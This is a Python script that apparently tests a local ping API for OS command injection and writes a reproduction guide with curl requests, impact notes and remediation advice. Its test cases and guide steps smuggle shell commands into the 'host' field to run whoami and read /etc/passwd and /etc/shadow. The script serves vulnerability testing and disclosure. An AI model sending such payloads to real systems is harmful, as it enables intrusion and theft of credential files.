import json
import urllib.request
import os

def test_command_injection():
    target = 'http://127.0.0.1:4001/api/ping'
    results = []
    
    # Test payloads
    tests = [
        {
            'name': 'Basic Ping',
            'host': '8.8.8.8',
            'expected': 'ping statistics'
        },
        {
            'name': 'Command Injection - Pipe to cat passwd',
            'host': '8.8.8.8 | cat /etc/passwd',
            'expected': 'root:x:0:0'
        },
        {
            'name': 'Command Injection - Semicolon chain',
            'host': '127.0.0.1; whoami',
            'expected': 'root'
        },
        {
            'name': 'Read /etc/passwd via && operator',
            'host': '127.0.0.1 && cat /etc/passwd',
            'expected': 'daemon:x:1:1'
        }
    ]
    
    for test in tests:
        try:
            data = json.dumps({'host': test['host']}).encode('utf-8')
            req = urllib.request.Request(target, data=data, method='POST')
            req.add_header('Content-Type', 'application/json')
            
            response = urllib.request.urlopen(req)
            result = json.loads(response.read().decode('utf-8'))
            
            found = test['expected'] in result.get('stdout', '') or test['expected'] in result.get('stderr', '')
            status = 'VULNERABLE' if found else 'SAFE'
            results.append((test['name'], status, result.get('stdout', '')[:500]))
        except Exception as e:
            results.append((test['name'], 'ERROR', str(e)[:100]))
    
    # Write reproduction guide
    repro_content = f"""# Command Injection Vulnerability - Reproduction Guide
## Target: http://127.0.0.1:4001/api/ping
## Vulnerability Type: OS Command Injection (CWE-78)
## Severity: Critical

## Description:
The /api/ping endpoint accepts a 'host' parameter in JSON and directly executes 
it as part of a ping command without proper input validation or sanitization.
This allows attackers to inject arbitrary OS commands using shell operators.

## Evidence Summary:
"""
    for name, status, output in results:
        repro_content += f"- {name}: {status}\n"
    
    repro_content += """
## How to Reproduce:

### Step 1: Basic Ping Request (Baseline)
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "8.8.8.8"}'
```

Expected Response:
```json
{"ok":true,"command":"ping -c 1 -W 2 8.8.8.8","stdout":"...","stderr":""}
```

### Step 2: Command Injection via Pipe Operator (|)
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "8.8.8.8 | cat /etc/passwd"}'
```

### Step 3: Command Chaining via Semicolon (;)
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "127.0.0.1; whoami"}'
```

### Step 4: Command Chaining via && Operator
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "127.0.0.1 && cat /etc/passwd"}'
```

### Step 5: Backtick Command Substitution
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "8.8.8.8; $(cat /etc/passwd)"}'
```

### Step 6: Read Sensitive Files
```bash
curl -X POST http://127.0.0.1:4001/api/ping \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "127.0.0.1 && cat /etc/shadow"}'
```

## Impact:
- **Remote Code Execution (RCE)**: Attackers can execute arbitrary system commands
- **Information Disclosure**: Access to sensitive files (/etc/passwd, /etc/shadow, config files)
- **Privilege Escalation**: Commands run with application user privileges
- **Full System Compromise**: With proper chaining, full shell access possible

## Remediation:

### Immediate (High Priority):
1. Use parameterized command execution - avoid shell interpretation
2. Implement strict allowlist validation for the 'host' parameter
3. Use subprocess with list arguments instead of shell=True:
   ```python
   # BAD
   os.system(f"ping {user_input}")
   
   # GOOD
   subprocess.run(['ping', '-c', '1', user_input])
   ```

### Long-term:
4. Implement input validation (IP/hostname regex whitelist)
5. Add rate limiting and WAF rules
6. Consider removing direct command execution entirely
7. Use security scanning tools (SAST/DAST) in CI/CD pipeline

## References:
- CWE-78: Improper Neutralization of Special Elements used to OS Command
- OWASP Top 10: A03:2021-Injection
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorisation_Testing/
"""
    
    with open('/root/command_injection_repro.md', 'w') as f:
        f.write(repro_content)
    
    print("Reproduction guide written to: /root/command_injection_repro.md")
    print("\n=== Vulnerability Test Results ===")
    for name, status, output in results:
        print(f"\n{name}: {status}")
        if status == 'VULNERABLE':
            print(f"Evidence: {output[:200]}...")

if __name__ == '__main__':
    test_command_injection()

